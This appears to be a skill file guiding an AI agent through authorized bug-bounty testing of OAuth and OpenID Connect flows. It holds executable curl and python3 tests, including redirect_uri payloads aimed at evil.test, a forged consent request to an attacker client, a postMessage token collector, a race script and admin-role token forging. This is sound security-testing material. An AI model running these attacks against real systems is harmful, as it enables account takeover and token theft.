---
name: oauth
category: protocols
description: "Executable OAuth 2.0 and OpenID Connect flow testing: authorization code theft through redirect_uri and open-redirect chains, state and nonce binding, PKCE enforcement, token and client-secret leakage, scope escalation, token confusion, sender-constrained tokens, consent CSRF, transitional and cross-property SSO, with exact curl and python3 tests, the decision tree, false positives, evidence bar and the platform handoff."
aliases: ["oauth-flow", "oauth-code-theft", "oauth-consent"]
depends_on: [oauth-oidc-attacks]
---

# OAuth / OIDC

The class is a disagreement about which party validated which property before a credential was
issued or accepted: an AS that validated the wrong aspect, a client that did not bind the response
to its own flow, and a resource server that accepted the wrong token are three bugs with three
proofs. The exhaustive catalog (redirect_uri matrix, PKCE, mix-up, device code, dynamic
registration, JWT confusion, account linking, provider quirks) is owned by `oauth-oidc-attacks`;
DPoP proof construction by `authentication-jwt` Test 9. This file is the compact flow model plus
executable tests.

## Flow model and attack surface

Parties: the AS validates redirect and client metadata; the client binds state, nonce and the
response to its flow; the resource server validates purpose and audience; the user agent and mobile
app expose Referer, opener, postMessage, history, scheme interception and link races.

Endpoints: authorize (`/authorize` `/oauth/authorize` `/oauth20_authorize.srf`: redirect_uri,
response_type, state, nonce, scope, PKCE, consent); token (`/token` `/oauth/token`: client auth, code
binding, verifier, refresh, scope); callback (state, code handling, subresources, postMessage);
userinfo (access vs ID token); JWKS `/.well-known/jwks.json` and discovery
`/.well-known/openid-configuration` `/.well-known/oauth-authorization-server` (key confusion, flows,
scopes, PKCE, auth methods); introspect, revoke, register (token state, client auth, attacker
clients); device (consent, owner: `oauth-oidc-attacks`).

Registration: pre-registered redirect URIs; public vs confidential; `client_secret_basic`,
`client_secret_post` or `private_key_jwt`; dynamic registration. Token types: access (JWT or
opaque), refresh, ID token, code, device code. Flows: code with PKCE (redirect families, verifier
optional, replay), code without PKCE (exposed secret, interception), implicit fragment (Referer,
opener, history), hybrid `response_type=code token` (PKCE bypass), client credentials (app
impersonation), device/refresh (unseen consent, rotation, inheritance, binding).

## Mechanism: the assumption that breaks

| The assumption that breaks | Test |
|---|---|
| The AS only redirects to a registered URI | 2 |
| Domain match means destination match (open redirect on the callback) | 2, 6 |
| URL parsing is unambiguous on both sides | 2 |
| An intercepted code is useless without PKCE | 5 |
| The client must send a PKCE verifier | 4 |
| S256 is the only accepted challenge method | 4 |
| The client checks state on the callback | 3, 7 |
| state is unguessable and tied to this browser | 3 |
| The state cookie is opaque to the browser | 3 |
| The ID token is bound to this request (nonce) | 3, 10 |
| The credential never leaves the callback URL | 6 |
| The postMessage receiver is our own app | 6 |
| Another origin cannot read the fragment | 6 |
| A consent decision needs the user intent | 7 |
| A cookie on our domain was set by us | 7 |
| The token carries exactly what the user approved | 8 |
| The scope limits what the API can do | 8 |
| Revoking a scope stops access (refresh inheritance) | 8 |
| A secret in the app proves the app | 9 |
| Each token is valid only for its purpose | 10 |
| A signed token is a token for this service (aud/iss) | 10 |
| DPoP or mTLS binds the token to the key | 11 |
| A workflow token grants nothing beyond its step | 12 |
| Authority at issue equals authority at use | 12 |
| A token for app A is only for app A | 13 |
| The encoded token is opaque and well formed | 14 |
| The consent screen shows the real access | 8 |
| Anyone with the link is the intended audience | 14 |

## Decision tree

```
A host runs or consumes an OAuth/OIDC flow.
|
+- Do you control a client (registered, dynamic, observed)?
|  +- No -> enumerate client_id, redirect_uri and the authorize URL (Test 1).
|  +- Yes
|     +- Code or hybrid grant?
|     |  +- Redirect you influence delivers the code -> Test 2.
|     |  +- State checked and session-bound? Test 3; junk/replayed -> consent CSRF
|     |  |  (Test 7); valid but not bound -> fixation.
|     |  +- PKCE required? Test 4; no verifier or plain accepted -> theft is live.
|     |  +- Code bound at exchange (single use, client, redirect_uri)? Test 5.
|     +- Implicit or silent iframe? -> Test 6: opener, postMessage, Referer, history.
|     +- Consent or authorization decision? -> Test 7.
|     +- What does the token reach?
|        +- Broader scopes -> Test 8; ID/foreign token accepted -> Test 10;
|        +- DPoP/mTLS or cnf -> Test 11; SSO -> Test 13; intermediate -> Test 12.
|
+- Leak without redirect control? -> Test 6; capability link token -> Test 14.
+- Confidential credential in a bundle, APK or repo? -> Test 9.
+- Identity authority (email, owner, tenant) changes after issuance? -> Test 12.
```

Order follows the flow: discovery, redirect delivery, state and nonce binding, PKCE, exchange
binding, leakage, consent CSRF, scope, client authentication, token confusion, sender constraint,
transitional and race, cross-property, token construction.

## Test 1: Map the AS and capture the flow

```bash
export AS="https://as.example" CLIENT_ID="observed-client-id" REDIRECT="https://app.example/callback"
curl -sS "$AS/.well-known/openid-configuration" -o /tmp/oidc.json
curl -sS "$AS/.well-known/oauth-authorization-server"
python3 - <<'PY'
import json; c = json.load(open("/tmp/oidc.json"))
for k in "issuer authorization_endpoint token_endpoint userinfo_endpoint jwks_uri registration_endpoint introspection_endpoint revocation_endpoint device_authorization_endpoint response_types_supported grant_types_supported scopes_supported code_challenge_methods_supported token_endpoint_auth_methods_supported".split(): print(k, "=", c.get(k))
PY
curl -sS "https://app.example/login" | grep -oE 'client_id=[A-Za-z0-9._~-]{6,}' | sort -u
STATE=$(python3 -c 'import secrets;print(secrets.token_urlsafe(24))'); NONCE=$(python3 -c 'import secrets;print(secrets.token_urlsafe(24))')
AUTHZ="$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&scope=openid%20profile%20email&state=$STATE&nonce=$NONCE"
curl -sS -o /dev/null -D /tmp/authz.h -b /tmp/rp.jar -c /tmp/rp.jar "$AUTHZ"; grep -i '^location:' /tmp/authz.h
```

The Location carries `code` and `state`; a login page first means the browser lease holds the
session. Document every redirect_uri: its query and fragment shape feed Test 2.

## Test 2: redirect_uri validation and code delivery

```bash
python3 - <<'PY' > /tmp/redirects.txt
b = "https://app.example/callback"
print("\n".join([b+"/../evil", "https://app.example.evil.test/callback",
 "https://evil.test/app.example/callback", "https://app.example@evil.test/callback",
 "https://app.example%40evil.test/callback", b+"#https://evil.test", b+"#@evil.test",
 b+"?next=https://evil.test", "https://app.example//evil.test/callback",
 "https://app.example\\@evil.test/callback", "https://app.example./callback",
 "https://app.example:443/callback", "http://app.example/callback",
 "https://APP.EXAMPLE/callback", b+"/", "https://127.0.0.1/callback", "myapp://callback"]))
PY
while IFS= read -r R; do
  E=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$R")
  L=$(curl -sS -o /dev/null -D - -b /tmp/rp.jar "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$E&response_type=code&scope=openid&state=probe" | tr -d '\r' | awk 'tolower($1)=="location:"{print $2}')
  printf '%-55s %s\n' "$R" "${L:-<none>}"
done < /tmp/redirects.txt
for RT in code token "code token" id_token none; do
  E=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1]))' "$RT")
  curl -sS -o /dev/null -D /tmp/rt.h -b /tmp/rp.jar "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=$E&scope=openid&state=probe"
  echo "== $RT"; grep -i '^location:' /tmp/rt.h
done
```

Accepted means a redirect to the attacker destination, not a reflected parameter; a registered
callback taking `next`, `url`, `return_to` or `redirect` becomes delivery (Test 6). Then try URL and
double encoding, unicode normalization, `/../`, `./`, `//`, trailing dots, backslash, port
addition, fragment injection, a fresh client, and `response_type=code token`. The matrix is owned by
`oauth-oidc-attacks`.

## Test 3: state, nonce and session binding

```bash
curl -sS -o /dev/null -D /tmp/s0.h -b /tmp/rp.jar "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&scope=openid"
grep -i '^location:' /tmp/s0.h
curl -sS -o /dev/null -D /tmp/s1.h -b /tmp/rp.jar -c /tmp/rp.jar "$AUTHZ"
curl -sS -o /dev/null -D /tmp/s2.h -b /tmp/rp.jar -c /tmp/rp.jar "$AUTHZ"
grep -i '^location:' /tmp/s1.h /tmp/s2.h
CB=$(grep -i '^location:' /tmp/s1.h | sed 's/^[Ll]ocation: //' | tr -d '\r')
curl -sS -o /dev/null -w 'victim %{http_code}\n' -b /tmp/victim.jar -c /tmp/victim.jar "$CB"
for i in 1 2 3; do curl -sS -o /dev/null -D - -b /tmp/rp.jar "$AUTHZ" | tr -d '\r' | awk 'tolower($1)=="location:"{print $2}'; done > /tmp/locations.txt
python3 -c 'import base64,urllib.parse;s=[urllib.parse.parse_qs(urllib.parse.urlparse(l).query)["state"][0] for l in open("/tmp/locations.txt")];print(len(set(s)),[base64.urlsafe_b64decode(v+"="*(-len(v)%4))[:80] for v in s])'
```

Static, sequential, timestamp-derived or short states are predictable; a state in a cookie or
localStorage without integrity can be edited, and plain comparison or accepting state from the
query is a review finding. Decode the ID token: `nonce` must be present, match, and be checked
server-side; frontend-only validation or an unbound nonce lets a swapped ID token pass (Test 10).

## Test 4: PKCE enforcement and downgrade

```bash
python3 - <<'PY' > /tmp/pkce.env
import base64, hashlib, secrets
v = secrets.token_urlsafe(48)
print("VERIFIER=" + v)
print("CHALLENGE=" + base64.urlsafe_b64encode(hashlib.sha256(v.encode()).digest()).rstrip(b"=").decode())
PY
. /tmp/pkce.env
run() { # NAME METHOD CHALLENGE VERIFIER
  U="$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&scope=openid&state=probe"
  [ -n "$2" ] && U="$U&code_challenge_method=$2&code_challenge=$3"
  L=$(curl -sS -o /dev/null -D - -b /tmp/rp.jar "$U" | tr -d '\r' | awk 'tolower($1)=="location:"{print $2}')
  C=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.parse_qs(urllib.parse.urlparse(sys.argv[1]).query).get("code",[""])[0])' "$L")
  B="grant_type=authorization_code&code=$C&redirect_uri=$REDIRECT&client_id=$CLIENT_ID"
  [ -n "$4" ] && B="$B&code_verifier=$4"
  N="$1"; printf '%-10s ' "$N"
  curl -sS -o "/tmp/tok_${N}.json" -w '%{http_code}\n' -H 'Content-Type: application/x-www-form-urlencoded' -d "$B" "$AS/token"
}
run s256-ok S256 "$CHALLENGE" "$VERIFIER"
run s256-none S256 "$CHALLENGE" ""
run s256-bad S256 "$CHALLENGE" "definitely-not-the-verifier"
run plain plain "$VERIFIER" "$VERIFIER"
```

A token for `s256-none` means PKCE is advisory; `plain` means S256 can be downgraded; both make a
stolen code redeemable. Interception is separate: custom schemes are claimable and universal links
race, so check OS routing; the PKCE matrix is owned by `oauth-oidc-attacks`.

## Test 5: Code exchange binding

```bash
CT='Content-Type: application/x-www-form-urlencoded'
try() { N="$1"; curl -sS -o "/tmp/tok_${N}.json" -w "$N %{http_code}\n" "${@:2}" "$AS/token"; }
B="grant_type=authorization_code&code=$CODE&redirect_uri=$REDIRECT&client_id=$CLIENT_ID&code_verifier=$VERIFIER"
try first    -H "$CT" -d "$B"
try replay   -H "$CT" -d "$B"
try redirect -H "$CT" -d "grant_type=authorization_code&code=$CODE&redirect_uri=https://app.example/other&client_id=$CLIENT_ID&code_verifier=$VERIFIER"
try client   -u "$OTHER_ID:$OTHER_SECRET" -H "$CT" -d "grant_type=authorization_code&code=$CODE&redirect_uri=$REDIRECT&code_verifier=$VERIFIER"
```

A second token for the same code, a token for a different client id, or a token with a
redirect_uri other than the authorize request proves the binding is missing. Exchange a
victim-session code from attacker egress, and compare `client_secret_basic` with
`client_secret_post`.

## Test 6: Token leakage through callback, browser and logs

```bash
curl -sS -D /tmp/cb.h -o /tmp/cb.html "$REDIRECT?code=INTERCEPTED&state=probe"
tr -d '\r' < /tmp/cb.h | grep -iE '^(referrer-policy|content-security-policy|location):'
python3 - <<'PY'
import re
h = open('/tmp/cb.html', errors='replace').read()
print(sorted(set(re.findall(r'(?:src|href|action)=["\'](https?://[^"\' >]+)', h))))
print("meta referrer:", re.findall(r'<meta[^>]+name=["\']referrer["\'][^>]*>', h, re.I))
PY
curl -sS "https://app.example/static/app.js" -o /tmp/app.js
grep -nE 'postMessage|addEventListener\(.message' /tmp/cb.html /tmp/app.js | head -20
```

```python
# /tmp/collector.py: opener that records messages from the popup it opens.
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.end_headers()
        self.wfile.write(b"<script>addEventListener('message',e=>fetch('/log',{method:'POST',body:JSON.stringify({o:e.origin,d:e.data})}));open('https://app.example/callback')</script>")
    def do_POST(self):
        open('/tmp/posted.json','ab').write(self.rfile.read(int(self.headers.get('Content-Length',0)))+b'\n'); self.send_response(204); self.end_headers()
    def log_message(self,*a): pass
HTTPServer(("127.0.0.1",8000),H).serve_forever()
```

A third-party subresource receives the code in the Referer when the policy is absent or
`unsafe-url`; a wildcard postMessage or a targetOrigin derived from `event.origin`,
`document.referrer` or `location.hash` hands tokens to any opener; a fragment read by the opener is
the same theft. Query tokens persist in history, proxy, WAF and CDN logs, and debugging middleware
logs refresh tokens in POST bodies. Import the HAR, because the asset gate will not load an off-scope
attacker origin. Diff signed cookies across two accounts:
stable bytes are constants, variable bytes are the identity field.

## Test 7: Consent and callback CSRF, and cookie scope

```bash
curl -sS -c /tmp/victim.jar -b /tmp/victim.jar -o /tmp/consent.html "$AS/authorize?client_id=$ATTACKER_CLIENT&redirect_uri=https://evil.test/cb&response_type=code&scope=openid%20offline_access&state=probe"
python3 -c 'import re;h=open("/tmp/consent.html",errors="replace").read();a=re.search(r"<form[^>]+action=\"([^\"]+)\"",h);print("ACTION="+(a.group(1) if a else ""));print("FIELDS="+",".join(re.findall(r"<input[^>]+name=\"([^\"]+)\"",h)))' > /tmp/consent.env
. /tmp/consent.env
curl -sS -b /tmp/victim.jar -c /tmp/victim.jar -o /tmp/consent.out -w 'consent %{http_code}\n' -H "Origin: https://evil.test" -H "Referer: https://evil.test/" --data "client_id=$ATTACKER_CLIENT&redirect_uri=https://evil.test/cb&scope=openid%20offline_access&canary=hacks_go_here&consent=yes" "$ACTION"
grep -oiE 'location: [^ ]+|access_token=[^&" ]+|code=[^&" ]+' /tmp/consent.out | head
curl -sS -o /dev/null -D /tmp/toss.h -b /tmp/rp.jar -H 'Cookie: state=attacker-state; state=legit-state' "$AUTHZ"; grep -i '^location:' /tmp/toss.h
```

Consent accepted with a junk value is the finding (a field named like a CSRF token is not
validation). A parent-domain state or session cookie can be set from a sibling subdomain, and
SameSite does not help because siblings are same-site; `__Host-` is the fix. Login CSRF needs an
attacker-initiated, victim-completed flow.

## Test 8: Scope escalation, enforcement and inheritance

```bash
curl -sS -o /dev/null -D /tmp/scope.h -b /tmp/rp.jar "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&scope=openid%20profile%20admin%20write&state=probe"
grep -i '^location:' /tmp/scope.h
python3 - <<'PY'
import json, urllib.request
t = json.load(open('/tmp/tok.json')); print("granted:", t.get("scope"))
for p in ("/api/me", "/api/users", "/api/admin/settings", "/api/billing", "/api/export"):
    r = urllib.request.Request("https://app.example" + p, headers={"Authorization": "Bearer " + t["access_token"]})
    try: x = urllib.request.urlopen(r, timeout=10); print(p, x.status, x.read(80))
    except Exception as e: print(p, getattr(e, "code", e))
PY
curl -sS -u "$CLIENT_ID:$CLIENT_SECRET" -d "token=$ACCESS_TOKEN" "$AS/revoke" -o /dev/null -w 'revoke %{http_code}\n'
curl -sS -d "grant_type=refresh_token&refresh_token=$REFRESH_TOKEN&client_id=$CLIENT_ID&scope=read" "$AS/token" | python3 -m json.tool
```

The AS may grant scopes the client is not approved for, and the consent screen may not display
dangerous scopes; incremental authorization tests the same boundary. Broader token scope than
approved, an operation without a scope check, and a refresh keeping the original scope after
revocation are three findings. Enumerate each scope's capability with a token minted for it: a
narrow-sounding scope ("print") can grant read or write over storage or infrastructure.

## Test 9: Client authentication and secret exposure

```bash
curl -sS -o /tmp/cc_basic.json -w 'basic %{http_code}\n' -u "$CLIENT_ID:$CLIENT_SECRET" -d 'grant_type=client_credentials&scope=openid' "$AS/token"
curl -sS -o /tmp/cc_post.json -w 'post  %{http_code}\n' -d "grant_type=client_credentials&client_id=$CLIENT_ID&client_secret=$CLIENT_SECRET&scope=openid" "$AS/token"
curl -sS -o /tmp/leak.json -w 'leaked %{http_code}\n' -u "$LEAKED_ID:$LEAKED_SECRET" -d 'grant_type=client_credentials&scope=openid' "$AS/token"
curl -sS -u "$LEAKED_ID:$LEAKED_SECRET" -d "token=$ACCESS_TOKEN" "$AS/introspect" | python3 -m json.tool
curl -sS -u "$LEAKED_ID:$LEAKED_SECRET" -d "token=$ACCESS_TOKEN" "$AS/revoke" -o /dev/null -w 'revoke %{http_code}\n'
```

Vectors are mobile source, SPA bundles, git history and CI config, environment dumps, and docs with
real credentials. The secret must authenticate: impersonate the app, exchange an intercepted code
without PKCE, request an approved scope, read introspection, revoke tokens. A public client with no
secret is by design.

## Test 10: Token confusion at the resource server

```bash
curl -sS -o /dev/null -w 'id_token_as_at %{http_code}\n' -H "Authorization: Bearer $ID_TOKEN" "https://rs.example/api/me"
curl -sS -o /dev/null -w 'cross_client   %{http_code}\n' -H "Authorization: Bearer $AT_CLIENT_A" "https://rs-b.example/api/me"
curl -sS -o /dev/null -w 'foreign_issuer %{http_code}\n' -H "Authorization: Bearer $AT_FOREIGN_IDP" "https://rs.example/api/me"
python3 -c 'import base64,json;p=open("/tmp/id_token").read().strip().split(".")[1];p+="="*(-len(p)%4);print(json.dumps(json.loads(base64.urlsafe_b64decode(p)),indent=2))'
```

An ID token is for the client, not for authorizing API calls; a token minted for one client must
carry an audience the other resource server checks. Multiple trusted identity providers are the
issuer-confusion precondition: a token from the attacker's IdP is accepted when `iss` is not
validated. Algorithm and key attacks are owned by `authentication-jwt`.

## Test 11: Sender-constrained tokens (DPoP and mTLS)

Activate only when discovery, `cnf` claims or traffic indicate sender constraint; a bearer token
is not required to implement it. Proof generation is owned by `authentication-jwt` Test 9.

```bash
p() { curl -sS -o /dev/null -w "$1 %{http_code}\n" "${@:2}" "https://rs.example/api/me"; }
p no-proof        -H "Authorization: DPoP $AT"
p wrong-key       -H "Authorization: DPoP $AT" -H "DPoP: $PROOF_OTHER_KEY"
p replay          -H "Authorization: DPoP $AT" -H "DPoP: $PROOF"
p wrong-htu       -H "Authorization: DPoP $AT" -H "DPoP: $PROOF_WRONG_URI"
p stale-iat       -H "Authorization: DPoP $AT" -H "DPoP: $PROOF_STALE"
p bearer-fallback -H "Authorization: Bearer $AT"
p no-cert         -H "Authorization: Bearer $MTLS_AT"
p wrong-cert      -H "Authorization: Bearer $MTLS_AT" --cert /tmp/other.pem
```

The token endpoint validates a signed proof with `typ: dpop+jwt`, an allowed asymmetric algorithm
and a public JWK, binding the token to that key; a supplied JWK is not an authenticated identity.
The resource server verifies the signature and matches the JWK thumbprint to `cnf.jkt`; a valid
token with a proof under an unrelated key must fail. Check `htm`/`htu` against the method and URI
excluding query and fragment (RFC 9449), including normalization and reverse-proxy origin
reconstruction, plus `iat` freshness, `jti` replay and a server nonce. Resource proofs bind `ath` to
the token hash; token-endpoint proofs do not need it. For RFC 8705 mTLS, distinguish client auth at
issuance from sender constraint at access: compare the certificate thumbprint with `cnf.x5t#S256` or
trusted introspection metadata, and replay an owned token with no certificate and with a different
owned certificate. Where TLS terminates at a proxy, the certificate identity must reach the app
through a trusted path; caller-supplied certificate headers must not impersonate a client. A
DPoP-bound token accepted as plain Bearer is the finding; report the missing invariant and the
action reached, not "proof of possession defeated".

## Test 12: Transitional flows and the multi-step race

```bash
curl -sS -D /tmp/reset.h -o /tmp/reset.out -d 'email=victim@example.test' "https://app.example/forgot"
grep -iE 'token|ticket|code' /tmp/reset.h /tmp/reset.out | head
curl -sS -o /dev/null -w 'intermediate %{http_code}\n' -H "Authorization: Bearer $INTERMEDIATE" "https://app.example/api/me"
curl -sS -o /tmp/step.html -w 'step_page %{http_code}\n' "$STEP_URL"
python3 -c 'import re;h=open("/tmp/step.html",errors="replace").read();print(sorted(set(re.findall(r"(?:src|href|action)=[\"\x27](https?://[^\"\x27 >]+)",h))))'
```

```python
# /tmp/oauth_race.py: authorize as A, mutate the identity field, then consume in parallel.
import json, threading, urllib.parse, urllib.request
B, A, C = "https://app.example", "<authorize URL A>", "<registered callback>"
def req(u, d=None, h=None, m=None): return urllib.request.urlopen(urllib.request.Request(u, data=d, headers=h or {}, method=m), timeout=10)
c = urllib.parse.parse_qs(urllib.parse.urlparse(req(A).geturl()).query)["code"][0]
t = threading.Thread(target=lambda: req(B+"/api/account/email", b'{"email":"victim@example.test"}', {"Content-Type":"application/json","Cookie":"session=<A>"}, "PATCH")); t.start()
b = urllib.parse.urlencode({"grant_type":"authorization_code","code":c,"redirect_uri":C,"client_id":"<client>"}).encode()
tok = json.load(req("<token endpoint>", b, {"Content-Type":"application/x-www-form-urlencoded"}, "POST")); t.join(); print(tok.get("id_token","")[:40])
```

Every transitional flow (forgot-password, step-up MFA, account merge, social binding,
suspicious-login challenge, recovery) may issue an intermediate token or code that reaches data
beyond its step or leaks via Referer. For the race, change an authority value the flow later reads
(email, owner_id, scope) between issuance and consumption; if the token binds the original identity
while the session binds the new one, authorization breaks.

## Test 13: Cross-property SSO and the token graph

```bash
for H in app.example app2.example admin.example; do curl -sS "https://$H/login" -o "/tmp/$H.html"; done
python3 - <<'PY'
import glob, re
for p in sorted(glob.glob('/tmp/app*.html') + glob.glob('/tmp/admin*.html')):
    t = open(p, errors='replace').read()
    print(p, sorted(set(re.findall(r'client_id["\'=: ]+([A-Za-z0-9._~-]{6,})', t))))
PY
curl -sS -o /dev/null -w 'A_to_B      %{http_code}\n' -H "Authorization: Bearer $AT_A" "https://app2.example/api/me"
curl -sS -o /dev/null -w 'B_to_A_admin %{http_code}\n' -H "Authorization: Bearer $AT_B" "https://admin.example/api/me"
```

Map the inter-property graph first: every place one property trusts another's token is an escalation
path. Analyze SSO redirect parameters that move tokens cross-origin, whether app A's token works at
app B, and whether the attacker can initiate the binding flow for the victim to complete. Enumerate
every visible client_id, request each with different scopes, test cross-property acceptance.

## Test 14: Delimiter tokens and capability links

```bash
python3 - <<'PY'
import base64
t = "dXNlcjp1c2VyQGV4YW1wbGUudGVzdHxyb2xlOnVzZXJ8c2NvcGU6cmVhZA=="
raw = base64.b64decode(t + "=" * (-len(t) % 4)).decode()
print(raw, raw.split(":"))
for v in (raw + ":role:admin", raw.replace("role:user", "role:user|x:admin"), "role:admin|" + raw):
    print(base64.b64encode(v.encode()).decode())
PY
curl -sS -D /tmp/share.h -o /tmp/share.html "https://app.example/share/$CAPABILITY"
tr -d '\r' < /tmp/share.h | grep -iE '^(referrer-policy|content-security-policy):'
python3 -c 'import re;h=open("/tmp/share.html",errors="replace").read();print(sorted(set(re.findall(r"(?:src|href|action)=[\"\x27](https?://[^\"\x27 >]+)",h))));print(re.findall(r"<meta[^>]+name=[\"\x27]referrer[\"\x27][^>]*>",h,re.I))'
```

For a base64 token that decodes to a delimiter-separated string, treat each field as
parser-attackable: insert extra delimiters, truncate fields, swap order, and send each variant to
the consumer; pipe, colon or comma identity fields allow spoofing when the parser splits
inconsistently. For "anyone with the link" products, map the URL to the capability segment; an
analytics pixel, image or CDN script sends the token in the Referer when the policy is absent,
`unsafe-url` or overridable by a meta tag.

## Validation

1. Code theft: the code reaches a tester-controlled destination through redirect_uri manipulation,
   an open redirect on the registered path, or response-type confusion.
2. Consent or callback CSRF: an attacker-initiated flow completes in the victim session, or the
   victim account is linked to the attacker identity.
3. Leakage or confusion: a token or code is captured from a Referer, log row, postMessage receiver
   or storage and replayed; or an ID token, another client's token, or a foreign-issuer token
   reaches a protected operation.
4. Scope or PKCE: an unapproved scope performs a restricted operation, or a code is exchanged with
   no verifier, a wrong verifier, or after S256 to plain downgrade.
5. State or sender constraint: a cross-session, replayed or attacker-chosen state binds the wrong
   principal, or a DPoP- or certificate-bound token is accepted without the matching proof.
6. Cross-property or transitional: a token for app A reaches app B, or an intermediate token
   reaches data beyond its step.

## False positives

- Strict full-string redirect rejection is not a finding; a reflected parameter the AS never
  redirects to is not code theft.
- State random, server-side and session-bound, timing-safe and not read from the query, closes
  CSRF; missing SameSite alone is not a finding.
- PKCE with S256 only is a defense; not requiring it for a confidential client is a hardening note.
- A leak needs a receiver: a same-origin-only callback under a strict Referrer-Policy does not
  leak, and a token in a URL you requested is not a log leak.
- Presence-only postMessage, or an authorize variation that only reflects the value, is not theft
  or delivery; the credential must arrive at the attacker.
- A single-use code bound to client, redirect_uri and verifier is not usable after interception.
- An ID token rejected by the resource server, or a foreign token rejected on issuer, is not
  confusion.
- A missing DPoP/mTLS implementation is not a vulnerability when sender constraint is not
  advertised; a DPoP-bound token accepted as Bearer is.
- A public client with no secret is by design; a secret in a bundle or APK counts only when it
  authenticates and reaches data.
- Receiving a requested scope is not escalation; the claim is scope beyond approval, or the
  resource server acting without a scope check.
- A parent-domain cookie from a sibling subdomain needs a route to that subdomain and a trusting
  consumer.
- Step-scoped single-use intermediate tokens are not a finding; access beyond the step is.

## Chain to impact

| Chain | Steps | Severity shape |
|---|---|---|
| Code theft | Redirect delivery, then exchange or replay | Critical at the victim session |
| Consent, login or linking CSRF | Forge consent, bind victim to attacker identity, or link accounts | High to critical |
| Client secret | Impersonate the app, request any approved scope | High; cross-tenant if privileged |
| Token confusion | ID or foreign token accepted, then another tenant read | High to critical |
| Scope or refresh | Narrow-named scope, or revoked scope persisting via refresh | High |
| postMessage theft | Wildcard send, token in localStorage, replay on origin | Critical (given-016) |
| Intermediate token or race | Token beyond its step; identity mutated before use | High; ATO for reset/merge |
| Cross-property SSO | App A token reaches app B or its admin API | High to critical |
| Cookie toss or capability link | Parent-domain state cookie; link token leaked via Referer | High to medium |

## Evidence bar

- The full flow in order: authorize request, AS response (Location with code and state), token
  exchange, and the protected call. A single 200 is not the finding.
- Baseline and mutated request from the same session differing only in the tested step; two
  principals for CSRF, account linking, cross-tenant and scope claims.
- Code theft: the destination that received the code and the exchange that turned it into a token,
  including the single-use result on the second attempt.
- Leakage or confusion: the request that carried the credential out, and the claims (iss, aud,
  purpose) next to the endpoint that accepted the token, plus a rejected control.
- Sender constraint: the valid binding working and the negative proof or certificate failing, both
  signed by keys you own; scope: granted next to the operation that exceeded it.
- The exact bypass condition when a defense exists; the postcondition at each hop when chained.

Rejected: reflection only, a token with no protected call, your own account mutation, an untested
ID token, an assumed DPoP implementation, UI-only screenshots, and browser delivery you did not
perform. No live token, code, secret or password: truncate or hash it.

## Platform execution path

1. `chain-building` with `vulnclass="oauth"` before the first request for the class skeleton
   and proof bar; `family="protocols"` or `text` when the name does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm host and class are in
   scope and payable; `action="detail"` when policy bounds account, SSO or OAuth testing.
3. `obsidra_test_account`: `action="plan"` with `host`/`signup_url`; `action="register"` with
   `max_accounts=2` and `role`; `action="list"` for ids; `action="lease"` with `owner`;
   `action="reveal"` with `reveal=true` only when needed; `action="email_check"` with
   `subject_contains`, `link_regex` or `otp_regex`; `action="delete"` at the end.
4. `traffic_search` with `host`, `contains` (`authorize`, `callback`, `token`, `redirect_uri`,
   `code=`), `body_contains` (`access_token`, `id_token`, `state`), `limit` at most 10 and `page`;
   `traffic_get` with `id`; `traffic_blob` with `hash` when truncated.
5. `browser_session` with `action="open"` then `action="navigate"` and `lease_id`;
   `action="audit_identity"` and `action="checkpoint"` around a login; `action="screenshot"`;
   `action="har"` for a browser-captured popup, Referer or postMessage flow, because the asset gate
   will not load an off-scope attacker origin; imported rows are found by `traffic_search`.
6. `insert_assets` with one `endpoint` per surface using `url`, `method` and `params` as
   `{location, name, value, type}`; `record_fact` once per verdict with `summary`, `detail`,
   `evidence`, `confidence` and `facts[]`.
7. `report_finding` with `vulnclass="oauth"`, `name` (class plus endpoint, at most 96 characters),
   `severity`, `summary`, `evidence`, `description` (root cause), `impact`, `remediation`,
   `asset_ids`, `intent_id` and `traffic_refs` with roles `baseline`, `proof`, `verification`,
   `supporting`.
8. `bind_finding_traffic` with the standalone `finding_id` and verified `traffic_refs`; then
   `get_finding_traffic` and `update_finding_report` with the `evidence_version` actually read;
   `list_findings` or `list_task_findings` first to avoid a duplicate family;
   `update_finding_escalation` and `confirm_finding_escalation` when the chain raises impact;
   `honeypot_check` before a login or consent loop.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `vendor-010` | The provider issues a credential but RP handling diverges: flip the response type, drive the deny branch, read the code from an open redirect's Referer. Basis of Test 2 and 6. |
| `vendor-011` | A sibling subdomain sets a parent-domain cookie with a narrower path and wins precedence for state or session. SameSite does not help; `__Host-` is the fix. Basis of Test 7. |
| `synack-001` | Consent was a cross-site POST with an unvalidated parameter named `canary`, plus the authorize page's prerequisite cookie; forced consent with mail scopes became mailbox access. Basis of Test 7. |
| `synack-017` | The refresh endpoint trusted a body username and did not require the old token; an SSO redirect leaked page content beside the 302; signature-only JWT validation. Basis of Test 5, 8, 10. |
| `given-014` | A retired unauthenticated page posted all of localStorage to `window.opener` with targetOrigin `*` on load. Basis of Test 6. |
| `given-016` | The token lived in localStorage and the wildcard postMessage dumped it; replay wrote the keys on the target origin. Basis of Test 6. |
| `synack-048` | Origin checks were absent, substring (`includes`) and `window.origin` comparisons (`null` in a sandbox) were bypassable. Basis of Test 6. |
| `synack-063` | A dangling CNAME handed over a subdomain, whose script set a parent-domain cookie for the whole domain. Basis of Test 7. |

## Summary

OAuth security depends on strict redirect URI validation, state and nonce binding, PKCE
enforcement, exact code exchange binding, and token audience and purpose restriction; each omission
opens a distinct path to account takeover. The deep catalog is owned by `oauth-oidc-attacks`; this
file keeps the compact flow model and executable tests.
